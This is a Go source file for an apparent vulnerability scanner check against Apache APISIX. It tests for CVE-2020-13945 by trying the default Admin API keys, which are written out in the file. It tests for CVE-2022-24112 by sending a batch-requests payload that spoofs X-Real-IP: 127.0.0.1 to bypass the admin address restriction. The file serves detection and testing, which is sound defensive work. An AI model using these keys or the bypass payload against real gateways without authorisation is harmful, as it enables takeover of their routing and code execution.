package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(APISIX{}) }

const (
	ruleAPISIXKey   = "app.apisix.cve-2020-13945"
	ruleAPISIXBatch = "app.apisix.cve-2022-24112"
)

// apisixKeys are the Admin API keys APISIX's conf/config-default.yaml ships
// (before 3.0), used where config.yaml sets none.
var apisixKeys = []struct{ key, role string }{
	{"edd1c9f034335f136f87ad84b625c8f1", "admin"},
	{"4054f7cf07e344346cd3f287985e76a2", "viewer"},
}

// APISIX checks Apache APISIX's Admin API for CVE-2020-13945 (the default
// keys, before 3.0 where the configuration doesn't replace them): with
// the admin key, anyone who reaches the Admin API changes the gateway's
// routes, and through the serverless plugins runs Lua (code) on it.
//
// It asks the Admin API for the routes list, without a key (refused, by
// a server naming itself APISIX) and with each default key: listed with
// one, it's in use. GET requests only. Validated on 2.11.0 with the
// default keys and with a key of its own in test/labs/apisix.
//
// Where the Admin API refuses the caller's address (allow_admin, as
// shipped: 127.0.0.0/24), it checks for CVE-2022-24112 (before 2.12.1,
// 2.10.4): the batch-requests plugin sends each request it's given to
// APISIX from 127.0.0.1 with the headers it's given, and APISIX trusts
// X-Real-IP from 127.0.0.1, so X-Real-IP: 127.0.0.1 passes the address
// rule. It batches the routes list with the default admin key, without
// X-Real-IP (refused) and with it (tried up to 20 times: APISIX adds its
// own X-Real-IP, and which one counts changes): listed, the Admin API is
// anyone's.
// The batch is a POST; the request it carries is the same GET.
type APISIX struct{}

func (APISIX) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.apisix",
		Name: "Apache APISIX Admin API default key (CVE-2020-13945)",
		Description: "On APISIX, lists the Admin API's routes with the default admin and viewer keys: listed with one " +
			"(and refused without), the key is in use. GET requests only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "apisix", "auth", "default-credentials"},
		Rules:         []string{ruleAPISIXKey, ruleAPISIXBatch},
	}
}

func (APISIX) Run(ctx context.Context, env *engine.Env) error {
	routes := env.Target.ResolveReference(&url.URL{Path: "/apisix/admin/routes"}).String()
	// APISIX names itself in every response (its root is often a 404,
	// which the collected pages leave out): ask the Admin API directly.
	noKey, err := env.HTTP.Get(ctx, routes)
	if err == nil && noKey.Response.StatusCode == http.StatusForbidden && strings.HasPrefix(noKey.Response.Header.Get("Server"), "openresty") {
		apisixBatch(ctx, env)
		return nil
	}
	if err != nil || !strings.HasPrefix(noKey.Response.Header.Get("Server"), "APISIX") ||
		noKey.Response.StatusCode == http.StatusOK || noKey.Response.StatusCode == http.StatusNotFound {
		return nil // not APISIX, open without a key, or no Admin API here
	}
	for _, k := range apisixKeys {
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, routes, nil)
		if err != nil {
			return nil
		}
		req.Header.Set("X-API-KEY", k.key)
		ex, err := env.HTTP.Do(req)
		// The routes: {"node": ...} on 2.x, {"list": ...} on 3.x.
		if err != nil || ex.Response.StatusCode != http.StatusOK || !apisixRoutesListed(string(ex.Body)) {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = "X-API-KEY: " + k.key
		ev.Highlight = "X-API-KEY"
		ev.Data = map[string]string{"key": k.key, "role": k.role,
			"shown": "the Admin API listed the routes with the default " + k.role + " key, and refused a request without one"}
		env.Emit(finding.Finding{RuleID: ruleAPISIXKey, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: routes, Method: http.MethodGet, Parameter: "X-API-KEY", ParameterIn: "header"},
			Evidence: ev})
		return nil
	}
	return nil
}

// apisixBatchTries bounds the batches sent with X-Real-IP.
const apisixBatchTries = 20

// apisixRoutesListed reports whether body is APISIX's routes list.
func apisixRoutesListed(body string) bool {
	return strings.Contains(body, `"node"`) || strings.Contains(body, `"list"`)
}

// apisixBatch asks batch-requests for the Admin API's routes list with
// the default admin key, without X-Real-IP and with X-Real-IP: 127.0.0.1:
// refused, then listed, is CVE-2022-24112.
func apisixBatch(ctx context.Context, env *engine.Env) {
	batch := env.Target.ResolveReference(&url.URL{Path: "/apisix/batch-requests"}).String()
	send := func(realIP bool, pad int) (*httpx.Exchange, int, string) {
		h := map[string]string{"X-API-KEY": apisixKeys[0].key}
		// Headers of no meaning, more each try: the order APISIX's table
		// gives the two X-Real-IPs depends on what else is in it.
		for i := range pad {
			h["X-Yawast-"+strconv.Itoa(i)] = "1"
		}
		if realIP {
			h["X-Real-IP"] = "127.0.0.1"
		}
		body, _ := json.Marshal(map[string]any{"pipeline": []map[string]any{{"method": "GET", "path": "/apisix/admin/routes", "headers": h}}})
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, batch, bytes.NewReader(body))
		if err != nil {
			return nil, 0, ""
		}
		req.Header.Set("Content-Type", "application/json")
		// A connection each: which X-Real-IP counts is set by the worker
		// that takes it.
		req.Close = true
		ex, err := env.HTTP.Do(req)
		if err != nil || ex.Response.StatusCode != http.StatusOK {
			return nil, 0, ""
		}
		var answers []struct {
			Status int    `json:"status"`
			Body   string `json:"body"`
		}
		if json.Unmarshal(ex.Body, &answers) != nil || len(answers) != 1 {
			return nil, 0, ""
		}
		return ex, answers[0].Status, answers[0].Body
	}
	if _, st, _ := send(false, 0); st != http.StatusForbidden {
		return // no batch-requests, or the address rule doesn't hold there
	}
	// APISIX sends its own X-Real-IP (the caller's) beside the one given,
	// in an order that differs with the worker and the other headers:
	// a few in each run pass.
	var ex *httpx.Exchange
	for try := range apisixBatchTries {
		e, st, body := send(true, try)
		if e == nil {
			return
		}
		if st == http.StatusOK && apisixRoutesListed(body) {
			ex = e
			break
		}
	}
	if ex == nil {
		return
	}
	ev := ex.Evidence()
	ev.Payload = `{"pipeline":[{"method":"GET","path":"/apisix/admin/routes","headers":{"X-Real-IP":"127.0.0.1","X-API-KEY":"` + apisixKeys[0].key + `"}}]}`
	ev.Highlight = "X-Real-IP"
	ev.Data = map[string]string{"key": apisixKeys[0].key,
		"shown": "batch-requests listed the Admin API's routes (refused to this address) with X-Real-IP: 127.0.0.1 and " +
			"the default admin key, and was refused the same request without X-Real-IP"}
	env.Emit(finding.Finding{RuleID: ruleAPISIXBatch, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: batch, Method: http.MethodPost, Parameter: "X-Real-IP", ParameterIn: "body"},
		Evidence: ev})
}
